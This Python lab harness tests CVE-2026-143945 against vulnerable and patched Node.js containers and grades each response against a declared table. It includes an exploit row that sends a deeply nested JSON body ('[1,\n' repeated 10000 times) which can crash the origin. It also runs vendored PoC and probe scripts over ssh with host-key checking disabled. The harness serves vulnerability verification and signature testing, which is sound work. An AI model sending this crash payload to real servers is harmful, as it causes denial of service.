#!/usr/bin/env python3
r"""CVE-2026-143945 - run every declared request against a Node.js arm and record the answer.

What this harness is for
------------------------
One question per declared request: *is the answer this server gives the answer the lane's table says
it gives?* Both the requests and their expected answers come from `gen_store_entry.py`, the same
table that renders `controller/signatures/signatures.yaml`, `arms.tsv` and `app/arms/<arm>.json`, so
the entry, the container, the manifest and the harness cannot quote four different lists. Reading the
rows out of `app/arms/<arm>.json` instead - as an earlier version of this file did - lost the request
body: the derived doc carries `request_bytes`/`request_sha256` but not the body itself, so every row
was sent with an empty body and the exploit row was recorded as a 0-byte request that "matched"
nothing (the same class of fault as lab/apim-139934 and lab/exploits/CVE-2026-142748, where the
audited answer and the served answer were two different files).

The vendor's code is in the container, so it does the answering; this harness only sends, records
and grades. That split is why this lane can be believed: nothing in `app/` simulates Node.js -
`app/http-target.js` is upstream's server vendored byte-for-byte (sha256
0c775bbad086fa823f9c98c45a288e1f5d557edd3b41a48091ce611666390312), and the payload bytes are the
reference PoC's own (`gen_store_entry.py --check-payload` proves the table and
`reference_remote_poc.build_payload` agree at 8 depths).

Effect, not just answer
-----------------------
A `blocked` verdict needs `proof.effect_observed` (docs/EXPLOIT-CORPUS.md); a signature that merely
fires is not a stopped attack. This exploit's effect is two things the engine does to itself, and both
are read from the engine rather than asserted:

  1. `local_poc.js`, vendored, run *inside the arm's container* (`podman exec`). It prints the
     engine's own `node`/`v8` versions, the caught `SyntaxError`, and then what
     `String.prototype.split()` returns for the string that failed to parse: on 26.15.0
     `typeof=string isArray=false length=3` where an Array of 10001 is required - the type confusion
     the CVE is named for; on 26.15.1 `isArray=true length=10001`. It ends with `result: VULNERABLE`
     or `result: clean`. The reference labels its HTTP mode probabilistic and its local mode
     deterministic, so the local probe is the half recorded as proof.
  2. The container's exit state around the exploit request. A vulnerable server that dies leaves
     `Status=exited ExitCode=139` (SIGSEGV); that is read through `podman inspect` before and after
     the request, so "the request crashed the origin" is a measurement on the container, not an
     inference from a missing response. A patched server answers 200 and stays `running`.

  3. The reference CLI's own verdict (`reference-poc-<arm>.txt`): `reference_remote_poc.py` classifies
     a dead target itself ("connection closed with no response", exit 1), so the reference's reading
     of the exchange is on the record next to this harness's, rather than only this harness's.

Transport: one raw-socket sender for every row
---------------------------------------------
Two senders used to exist here - `http.client` for short bodies, a raw socket for long ones - and only
the short one de-chunked, so a chunked reply was graded with the chunk-size line still glued to the
front of the body (`observed: '200 22\r\nparse error...'`). One `send_raw()` now answers every row:
it writes the request bytes, reads the reply to EOF (`Connection: close`, so EOF is the end of the
response), parses status, headers, and de-chunks a `Transfer-Encoding: chunked` body. A reply of zero
bytes - the crash signature - is a value (`status=None`, `answer() == "crash"`), not an exception, and
`http.client` cannot even represent it (it raises on an empty response).

Usage
-----
    ./poc.py all                                     # both arms -> data/lab/poc-runs/CVE-2026-143945-<ts>/
    ./poc.py all --out /tmp/dry --dry-run            # print the matrix, send nothing
    ./poc.py vuln  [--target-url http://host:port] [--out DIR]
    ./poc.py patched --runtime docker --ssh ''       # a local container instead of ff-apache02
    ./poc.py probe vuln                              # only the vendored local probe, no HTTP

`--dry-run` exists because every other artefact in this lane cites this one: a harness that exits 0
having sent nothing is the failure mode the sibling lanes each recorded once (lab/iis-145705/poc.py
friction-107). Here a dry run prints the rows and writes only `check-<arm>.txt` saying "not sent".
"""
import argparse
import hashlib
import http.client
import importlib.util
import json
import os
import re
import socket
import subprocess
import sys
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import gen_store_entry  # noqa: E402  the lane's table: ARMS, REQUESTS, request_body(), expected_for()

DEFAULT_SSH_USER = "operator"  # the dispatch account on every lab victim host (lab/manifest.json)
DEFAULT_SSH_KEY = os.path.join(os.path.expanduser("~"), ".ssh", "fleet_dispatch_key")

# The vendored reference PoC. Imported once, at module level, so an import error is loud at startup
# rather than inside one row, and so `run_reference_cli` can execute the same file it is imported from
# (an earlier version kept a separate `REFERENCE` string and then resolved a different name).
REFERENCE_PATH = os.path.join(HERE, "reference_remote_poc.py")
# The vendored local probe's digest, cited in the transcript header. It is a constant rather than part of
# that header literal because the hash makes the line 127 characters and the ruff gate caps lines at 120 -
# the committed transcripts print the same line, so wrapping it would have changed the evidence.
LOCAL_POC_SHA256 = "c84aa6c9f59a9c22e5a26e901091fa6f0d71e58ed723c6b96a6e920f0a1b4312"
_spec = importlib.util.spec_from_file_location("reference_remote_poc", REFERENCE_PATH)
reference = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(reference)


# ---------------------------------------------------------------------------
# the table: arms, rows, expectations
# ---------------------------------------------------------------------------
def arm_specs() -> dict:
    """{role: arm facts} from `gen_store_entry.render_arm_specs()` - the function that writes
    `app/arms/<role>.json`, called here so the harness and the committed doc cannot disagree."""
    return gen_store_entry.render_arm_specs()


def arm_spec(role: str) -> dict:
    """One arm's facts: container, image, version, port, host, ip."""
    return arm_specs()[role]


def routes(role: str) -> list:
    """The declared requests - `gen_store_entry.REQUESTS`, the table itself.

    An earlier version read `app/arms/<role>.json` instead. That file carries the label, method, path,
    request digest and expected answer but not the body (it is a *record* of the request, not its
    definition), so every row was sent with an empty body - the depth-10000 exploit row included, at 0
    bytes where its own `request_bytes` field said 40002. The digest of what is actually sent is now
    checked against that field (see `check_route`), which is what turns "the table matches the
    container" from a comment into an assertion.
    """
    return list(gen_store_entry.REQUESTS)


def expected_for(role: str, row: dict) -> list:
    """Every answer the table allows for `row` on `role`, in `answer()`'s canonical shape.

    `gen_store_entry.expected_for` returns the declaration (`{"status": 200, "body": ...}`, or
    `{"status": "200-or-crash", "allowed": [...]}` for a row the vulnerable arm may crash on); this
    turns it into the strings a real response is compared against. One function feeds both the
    transcript and the grade, which is the point - the printed expectation is the compared value.
    """
    declared = gen_store_entry.expected_for(role, row)
    if "allowed" in declared:
        return [str(item) for item in declared["allowed"]]
    if str(declared["status"]) == "crash":
        return ["crash"]
    return [answer(declared["status"], declared["body"])]


# ---------------------------------------------------------------------------
# the container side: is it up, what is its exit code, start it if it died
# ---------------------------------------------------------------------------
def ssh_target(role: str, ssh: str) -> str:
    """`user@ip` for the arm. The arm row's `host` is a name (`ff-apache02`) that this work host does
    not resolve - only its `ip` does - so using `host` made every `podman exec` die with
    `Could not resolve hostname` and every container state read come back empty."""
    spec = arm_spec(role)
    return "%s@%s" % (DEFAULT_SSH_USER, spec["ip"])


def runtime_argv(ssh: str, ssh_key: str, runtime: str, command: str) -> list:
    """`podman ...` locally or `sudo -n podman ...` over ssh, the split lab/xdb-127507 uses.

    The remote needs `sudo -n`: the victim containers live in root's podman on ff-apache02, and
    rootless `podman ps` answers "no such container" for them (recorded for this lane - the images
    exist, the containers exist, and only `sudo -n podman` can see them).
    """
    if ssh:
        return ["ssh", "-i", ssh_key, "-o", "StrictHostKeyChecking=no", ssh,
                "sudo -n %s %s" % (runtime, command)]
    return [runtime] + command.split()


def container_state(role: str, ssh: str, ssh_key: str, runtime: str) -> dict:
    """`{status, exit_code}` for the arm's container, read through the runtime.

    `exited 139` after an exploit request is what the CVE's DoS branch leaves behind (SIGSEGV). Three
    outcomes are distinguished, because the first run collapsed all three into `absent`: a container
    that does not exist, a runtime call that failed for another reason (reported as `unreachable` with
    the error, never as `absent` - that is how a wrong ssh name looked like a dead victim), and a
    container that reports a state.
    """
    spec = arm_spec(role)
    container = spec["container"]
    try:
        proc = subprocess.run(runtime_argv(ssh, ssh_key, runtime,
                                           "inspect -f '{{.State.Status}} {{.State.ExitCode}}' %s"
                                           % container),
                              capture_output=True, text=True, timeout=60)
    except (subprocess.TimeoutExpired, OSError) as exc:
        return {"container": container, "status": "unreachable", "exit_code": None,
                "error": "%s: %s" % (type(exc).__name__, exc)}
    out = proc.stdout.strip()
    if proc.returncode != 0:
        error = (proc.stderr or "").strip()
        status = "absent" if "no such" in error.lower() else "unreachable"
        return {"container": container, "status": status, "exit_code": None, "error": error[:300]}
    status, _, code = out.partition(" ")
    return {"container": container, "status": status,
            "exit_code": int(code) if code.strip().lstrip("-").isdigit() else None}


def ensure_running(role: str, ssh: str, ssh_key: str, runtime: str) -> dict:
    """Start the container if it is stopped, and report what had to be done.

    An exploit that crashes the origin would poison every later row, so the harness restarts before
    each row and records `restarted: true` rather than letting the next row inherit a dead server -
    the same reason lab/xdb-127507/poc.py removes its evidence file before each send instead of
    trusting what is lying around.
    """
    state = container_state(role, ssh, ssh_key, runtime)
    if state["status"] == "running":
        return {**state, "restarted": False}
    container = arm_spec(role)["container"]
    started = subprocess.run(runtime_argv(ssh, ssh_key, runtime, "start %s" % container),
                             capture_output=True, text=True)
    state = container_state(role, ssh, ssh_key, runtime)
    if started.returncode != 0:
        return {**state, "restarted": False, "start_error": (started.stderr or "").strip()[:200]}
    return {**state, "restarted": True}


def run_local_poc(role: str, ssh: str, ssh_key: str, runtime: str, depth: int = 10000) -> dict:
    """Run the vendored reference probe inside the arm's container and keep its whole output.

    This is the deterministic half of the evidence: the HTTP path shows one of two manifestations and
    depends on heap layout, while the probe shows the corruption itself, in the same container the
    HTTP request reaches, and names the engine versions while it is at it (step 0 of the skill: prove
    the deployed version is in the CVE's range - here v26.15.0, in `>= 26.0.0, < 26.15.1`).
    """
    state = ensure_running(role, ssh, ssh_key, runtime)
    proc = subprocess.run(runtime_argv(ssh, ssh_key, runtime,
                                       "exec %s node /opt/app/local_poc.js %d"
                                       % (arm_spec(role)["container"], depth)),
                          capture_output=True, text=True, timeout=300)
    text = proc.stdout + (("\n[stderr]\n" + proc.stderr) if proc.stderr.strip() else "")
    match = re.search(r"^result: (\S+)$", text, re.M)
    return {"exit_code": proc.returncode, "verdict": match.group(1) if match else None,
            "versions": (text.splitlines() or [""])[0].strip(), "output": text,
            "container": state["container"],
            "expected_verdict": "VULNERABLE" if role == "vuln" else "clean"}


def run_reference_cli(role: str, ssh: str, ssh_key: str, runtime: str, depth: int = 10000) -> dict:
    """Run the vendored reference PoC's own CLI against the arm and keep its output verbatim.

    Run locally, not over ssh: `reference_remote_poc.py` lives in this repository, not on the victim
    host, and the arm's container is a Node image with no Python in it (the first version of this
    function built `ssh … <repository>/.venv/bin/python …`, a path that only exists
    on the work host, and recorded exit 127 "No such file or directory" as the reference's verdict).
    The PoC only needs a TCP connection to the target, which the work host has - and running it here is
    also what a real remote attacker does: nothing about the request depends on where it is sent from.

    The reference classifies a dead target itself (`connection closed with no response`, exit 1), so
    its reading of the exchange is on the record next to this harness's. It opens its own connection,
    which is why it is a separate artefact rather than a second send inside a row.
    """
    spec = arm_spec(role)
    argv = [sys.executable, REFERENCE_PATH, spec["ip"], str(spec["port"]), "--depth", str(depth)]
    try:
        proc = subprocess.run(argv, capture_output=True, text=True, timeout=180)
    except (subprocess.TimeoutExpired, OSError) as exc:
        return {"command": " ".join(argv), "exit_code": None, "output": "run failed: %s" % exc}
    return {"command": " ".join(argv), "exit_code": proc.returncode,
            "output": (proc.stdout + (("\n[stderr]\n" + proc.stderr)
                                      if proc.stderr.strip() else "")).strip()}


# ---------------------------------------------------------------------------
# the HTTP side: one sender, one response parser, one answer shape
# ---------------------------------------------------------------------------
def dechunk(body: bytes) -> bytes:
    """Join a chunked body's payload, ignoring the size lines.

    Node answers a small reply with `Transfer-Encoding: chunked` (`22\r\nparse error...\r\n0\r\n\r\n`)
    and `http.client` de-chunks it while a hand-rolled read does not - which is how an earlier run of
    this file recorded the body of a correct 200 as `'22\\r\\nparse error...'` and called it a mismatch.
    A malformed chunk stream returns the raw bytes rather than raising: the transcript should show what
    arrived, and a body the harness cannot parse is a finding, not a crash of the harness.
    """
    out, rest = b"", body
    try:
        while rest:
            size_txt, sep, rest = rest.partition(b"\r\n")
            if not sep:
                return body
            size = int(size_txt.split(b";")[0], 16)
            if size == 0:
                return out
            out += rest[:size]
            rest = rest[size:]
            _, sep, rest = rest.partition(b"\r\n")
            if not sep:
                return out
    except (ValueError, IndexError):
        return body


def send_raw(target: str, method: str, path: str, body: bytes, source: str = "") -> dict:
    """One request on a raw socket; the response's status, headers, body and body digest.

    `Connection: close` makes EOF the end of the response, so no Content-Length or chunk arithmetic is
    needed for a normal reply (chunked bodies are still de-chunked, see `dechunk`). A reply of zero
    bytes is `status=None` - the crash signature - and `ConnectionRefusedError` is reported as an error
    rather than raising, because a crashed origin must produce a row instead of ending the run.

    `source` binds the client end to a specific local address (lab/xdb-127507/gw-ab.py's
    `probe_source()`): the gateway memoises a quarantined source for `map_memo_ttl` seconds, so
    reusing one address makes the second answer come from the map rather than from the rule, and an A/B
    measured that way is measuring the memo. The whole 127.0.0.0/8 is local, so addresses like
    127.0.0.61 are usable as distinct peers (lab/xdb-127507's friction-107 was a harness that built
    five octets from a four-octet template and exited 0 with every request dead).
    """
    host, _, port = target.replace("http://", "").partition(":")
    headers = [("Host", "%s:%s" % (host, port)), ("User-Agent", "cve-2026-143945-poc"),
               ("Accept", "*/*"), ("Connection", "close")]
    if body:
        headers.insert(1, ("Content-Type", "application/json"))
        headers.insert(2, ("Content-Length", str(len(body))))
    request = ("%s %s HTTP/1.1\r\n" % (method, path)).encode("utf-8") + \
        "".join("%s: %s\r\n" % kv for kv in headers).encode("latin-1") + b"\r\n" + body
    try:
        conn = socket.create_connection(
            (host, int(port)), timeout=20,
            source_address=(source, 0) if source else None)
    except OSError as exc:
        return {"sent": False, "error": "%s: %s" % (type(exc).__name__, exc)}
    chunks = []
    try:
        conn.settimeout(20)
        conn.sendall(request)
        while True:
            chunk = conn.recv(65536)
            if not chunk:
                break
            chunks.append(chunk)
    except (socket.timeout, OSError) as exc:
        conn.close()
        return {"sent": True, "error": "%s: %s" % (type(exc).__name__, exc)}
    conn.close()
    raw = b"".join(chunks)
    if not raw:
        return {"sent": True, "status": None, "status_line": "", "headers": "", "body": "",
                "body_sha256": hashlib.sha256(b"").hexdigest(), "empty": True}
    head, sep, raw_body = raw.partition(b"\r\n\r\n")
    if not sep:
        head, raw_body = raw, b""
    lines = head.split(b"\r\n")
    status_line = lines[0].decode("latin-1", "replace")
    status = None
    if status_line.startswith("HTTP/"):
        bits = status_line.split(" ")
        status = int(bits[1]) if len(bits) > 1 and bits[1].isdigit() else None
    pairs = [tuple(header.decode("latin-1", "replace").split(":", 1)) for header in lines[1:] if b":" in header]
    transfer = [v for k, v in pairs if k.strip().lower() == "transfer-encoding"]
    body_out = dechunk(raw_body) if transfer and "chunked" in transfer[0].lower() else raw_body
    return {"sent": True, "status": status, "status_line": status_line,
            "headers": "\n".join(header.decode("latin-1", "replace") for header in lines[1:]),
            "body": body_out.decode("utf-8", "replace"),
            "body_sha256": hashlib.sha256(body_out).hexdigest()}


def send_head(target: str, path: str) -> dict:
    """HEAD through `http.client`, because a HEAD reply has headers and no body by definition.

    `send_raw` reads to EOF, which for a HEAD is correct but gives nothing to hash; `http.client`
    returns the status and headers without ever reading a body, so the row can be graded on the status
    alone - which is all the table declares for HEAD anyway.
    """
    host, _, port = target.replace("http://", "").partition(":")
    conn = http.client.HTTPConnection(host, int(port), timeout=20)
    try:
        conn.request("HEAD", path, headers={"User-Agent": "cve-2026-143945-poc", "Accept": "*/*",
                                            "Connection": "close"})
        resp = conn.getresponse()
        return {"sent": True, "status": resp.status,
                "status_line": "HTTP/%s %d %s" % ("1.1" if resp.version == 11 else resp.version,
                                                 resp.status, resp.reason),
                "headers": "\n".join("%s: %s" % kv for kv in resp.getheaders()),
                "body": "", "body_sha256": hashlib.sha256(b"").hexdigest()}
    except OSError as exc:
        return {"sent": True, "error": "%s: %s" % (type(exc).__name__, exc)}
    finally:
        conn.close()


def answer(status, body: str) -> str:
    """The canonical answer string: `200 parse error: SyntaxError; lines=1`, or `crash`.

    One formatter for the declared side and the measured side, so the value the transcript prints and
    the value the harness compares are produced by the same code. `crash` is a value here, not an
    exception path - it is what "the origin answered nothing" means to the table.
    """
    if status is None and body == "":
        return "crash"
    return ("%s %s" % (status, body.rstrip("\n"))).rstrip()


def check_route(role: str, target: str, row: dict, dry: bool) -> dict:
    """Send one declared row and grade it against the table - the same expectation the transcript prints.

    The bytes sent are `gen_store_entry.request_body(row)`, which `--check-payload` proves is
    byte-identical to the reference's `build_payload()` at every depth, so "what the store declares",
    "what the reference would send" and "what was actually sent" are one string, and the transcript
    records its digest so a later reader can tell the depth-8 body from the depth-10 one.
    """
    if dry:
        return {"label": row["label"], "method": row["method"], "path": row["path"], "sent": False,
                "expected": expected_for(role, row)}
    body = gen_store_entry.request_body(row).encode("utf-8")
    result = {"label": row["label"], "method": row["method"], "path": row["path"],
              "request_bytes": len(body), "request_sha256": hashlib.sha256(body).hexdigest(),
              "expected": expected_for(role, row)}
    declared = next((r for r in gen_store_entry.render_arm_specs()[role]["routes"]
                     if r["label"] == row["label"]), None)
    if declared and declared["request_bytes"] != len(body):
        # The table's own record of this request disagrees with what the table says to send.
        result["error"] = ("table inconsistency: declaring %d bytes, sending %d"
                           % (declared["request_bytes"], len(body)))
        result["match"] = None
        return result
    result.update(send_head(target, row["path"]) if row["method"] == "HEAD"
                  else send_raw(target, row["method"], row["path"], body))
    if result.get("error") and not result.get("empty"):
        result["match"] = None
        return result
    result["observed"] = answer(result.get("status"), result.get("body", ""))
    result["match"] = result["observed"] in result["expected"]
    return result


# ---------------------------------------------------------------------------
# one arm, and the run directory it produces
# ---------------------------------------------------------------------------
def run_arm(role: str, target: str, ssh: str, ssh_key: str, runtime: str, dry: bool) -> dict:
    """Everything one arm contributes to a run directory.

    Order matters: the two container-side probes run while the container is certainly alive, because
    the exploit row is allowed to kill it, and a probe that ran after the crash would report the
    corpse (`exec` on an exited container) rather than the engine.
    """
    out = {"role": role, "target": target, "routes": []}
    if dry:
        out["routes"] = [check_route(role, target, row, dry=True) for row in routes(role)]
        return out
    out["local_poc"] = run_local_poc(role, ssh, ssh_key, runtime)
    out["reference_cli"] = run_reference_cli(role, ssh, ssh_key, runtime)
    for row in routes(role):
        before = ensure_running(role, ssh, ssh_key, runtime)
        result = check_route(role, target, row, dry=False)
        after = container_state(role, ssh, ssh_key, runtime)
        out["routes"].append({**result, "container_before": before, "container_after": after})
    return out


def render_check(role: str, arm_result: dict) -> str:
    """The per-arm transcript: every declared row, what it asked, what the spec allows, what came back.

    The expectation lines come from the row result (`expected`), never re-derived here - a transcript
    that computes its own expectation is how lab/apim-139934 ended up auditing one answer while the
    server served another.
    """
    spec = arm_spec(role)
    lines = ["# CVE-2026-143945 %s arm (%s, image %s, %s:%s)"
             % (role, spec["version"], spec["image"], spec["host"], spec["port"]),
             "# requests and expectations from lab/node-143945/gen_store_entry.py;"
             " sent by lab/node-143945/poc.py to %s" % arm_result["target"], ""]
    for row in arm_result["routes"]:
        lines.append("%s %s  [%s]" % (row.get("method", "?"), row.get("path", "?"), row["label"]))
        if row.get("request_bytes") is not None:
            lines.append("  request %d bytes, sha256 %s"
                         % (row.get("request_bytes", 0), row.get("request_sha256", "")))
        lines.append("  expected: %s" % json.dumps(row.get("expected", [])))
        if not row.get("sent"):
            lines.append("  -> %s" % (row.get("error") or "not sent (dry run)"))
        else:
            lines.append("  observed: %s  body sha256 %s  -> %s"
                         % (json.dumps(row.get("observed", ""))[:120],
                            (row.get("body_sha256") or "")[:16],
                            "MATCH" if row.get("match") else "MISMATCH"))
        for key in ("container_before", "container_after"):
            state = row.get(key) or {}
            if state:
                lines.append("  #container %s: %s%s%s"
                             % (key.replace("container_", ""), state.get("status"),
                                " exit=%s" % state["exit_code"]
                                if state.get("exit_code") is not None else "",
                                " (restarted before this row)" if state.get("restarted") else ""))
        lines.append("")
    return "\n".join(lines) + "\n"


def render_exploit(role: str, row: dict) -> str:
    """The exploit row on its own, with the container state on both sides: the `exploit_<arm>` artefact."""
    lines = ["# CVE-2026-143945 exploit request, %s arm (%s)" % (role, arm_spec(role)["image"]),
             "# POST / with the reference payload: '[1,\\n' x 10000 + '1]'",
             "# request %d bytes, sha256 %s" % (row.get("request_bytes", 0),
                                                row.get("request_sha256", "")), ""]
    if row.get("error"):
        lines.append("no response: %s" % row["error"])
    else:
        lines.append(row.get("status_line", "(no status line)"))
        if row.get("headers"):
            lines.append(row["headers"])
        lines.append("")
        lines.append(row.get("body", ""))
    for key in ("container_before", "container_after"):
        state = row.get(key) or {}
        if state:
            lines.append("# %s: %s%s" % (key.replace("container_", ""), state.get("status"),
                                         " exit=%s" % state["exit_code"]
                                         if state.get("exit_code") is not None else ""))
    return "\n".join(lines) + "\n"


def write_arm(out_dir: str, role: str, arm_result: dict) -> None:
    os.makedirs(out_dir, exist_ok=True)
    with open(os.path.join(out_dir, "check-%s.txt" % role), "w", encoding="utf-8") as handle:
        handle.write(render_check(role, arm_result))
    if "reference_cli" in arm_result:
        entry = arm_result["reference_cli"]
        with open(os.path.join(out_dir, "reference-poc-%s.txt" % role), "w", encoding="utf-8") as fh:
            fh.write("# CVE-2026-143945 %s arm: the vendored reference CLI, run verbatim\n"
                     "# command: %s\n# exit status: %s  (the reference uses 1 for \"target is dead\")\n\n%s\n"
                     % (role, entry["command"], entry["exit_code"], entry["output"]))
    if "local_poc" in arm_result:
        probe = arm_result["local_poc"]
        with open(os.path.join(out_dir, "local-poc-%s.txt" % role), "w", encoding="utf-8") as fh:
            fh.write("# CVE-2026-143945 %(role)s arm: the vendored reference probe, run inside "
                     "%(container)s\n# reference poc/local_poc.js (sha256 %(sha)s)\n"
                     "# expected verdict: %(expected)s; got: %(verdict)s; exit %(status)s\n\n%(output)s\n"
                     % {"role": role, "container": probe["container"], "sha": LOCAL_POC_SHA256,
                        "expected": probe["expected_verdict"], "verdict": probe["verdict"],
                        "status": probe["exit_code"], "output": probe["output"]})
    for row in arm_result["routes"]:
        if row.get("label") == "post-root-depth10000":
            with open(os.path.join(out_dir, "exploit-%s.txt" % role), "w",
                      encoding="utf-8") as handle:
                handle.write(render_exploit(role, row))


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(
        description="run the CVE-2026-143945 request matrix against a Node.js arm")
    parser.add_argument("target", choices=("all", "vuln", "patched", "probe"))
    parser.add_argument("--out", help="run directory (default data/lab/poc-runs/CVE-2026-143945-<ts>)")
    parser.add_argument("--target-url", help="override http://ip:port from the arms table")
    parser.add_argument("--ssh", default=None,
                        help="user@host for podman (default user@ip from the table; '' = local)")
    parser.add_argument("--ssh-key", default=DEFAULT_SSH_KEY)
    parser.add_argument("--runtime", default="podman", choices=("podman", "docker"))
    parser.add_argument("--dry-run", action="store_true", help="build the rows, send nothing")
    args = parser.parse_args(argv)

    out_dir = args.out or os.path.join(
        REPO, "data", "lab", "poc-runs",
        "CVE-2026-143945-%s" % datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ"))

    if args.target == "probe":
        roles = ("vuln", "patched")
    else:
        roles = ("vuln", "patched") if args.target == "all" else (args.target,)

    results = {}
    for role in roles:
        spec = arm_spec(role)
        ssh = args.ssh if args.ssh is not None else ssh_target(role, args.ssh)
        target = args.target_url or "http://%s:%s" % (spec["ip"], spec["port"])
        if args.target == "probe":
            if args.dry_run:
                print("probe %s: would run node /opt/app/local_poc.js 10000 in %s"
                      % (role, spec["container"]))
                continue
            probe = run_local_poc(role, ssh, args.ssh_key, args.runtime)
            print("%s: %s (%s)" % (role, probe["verdict"], probe["versions"]))
            continue
        result = run_arm(role, target, ssh, args.ssh_key, args.runtime, args.dry_run)
        write_arm(out_dir, role, result)
        results[role] = result

    if args.target == "all":
        path = os.path.join(out_dir, "arms.json")
        merged = {"cve": "CVE-2026-143945", "generated_by": "lab/node-143945/poc.py",
                  "arms": {role: results.get(role, {}) for role in ("vuln", "patched")}}
        if os.path.exists(path):
            with open(path, encoding="utf-8") as handle:
                merged["arms"].update({k: v for k, v in json.load(handle).get("arms", {}).items()
                                       if k not in results})
        with open(path, "w", encoding="utf-8") as handle:
            json.dump(merged, handle, indent=2, sort_keys=True)
            handle.write("\n")
        for role, result in results.items():
            sent = [r for r in result["routes"] if r.get("sent")]
            print("%s: %d/%d rows sent, %d matched, local probe %s"
                  % (role, len(sent), len(result["routes"]),
                     sum(1 for r in sent if r.get("match")),
                     (result.get("local_poc") or {}).get("verdict", "(not run)")))
        print("run directory: %s" % out_dir)
    return 0


if __name__ == "__main__":
    sys.exit(main())
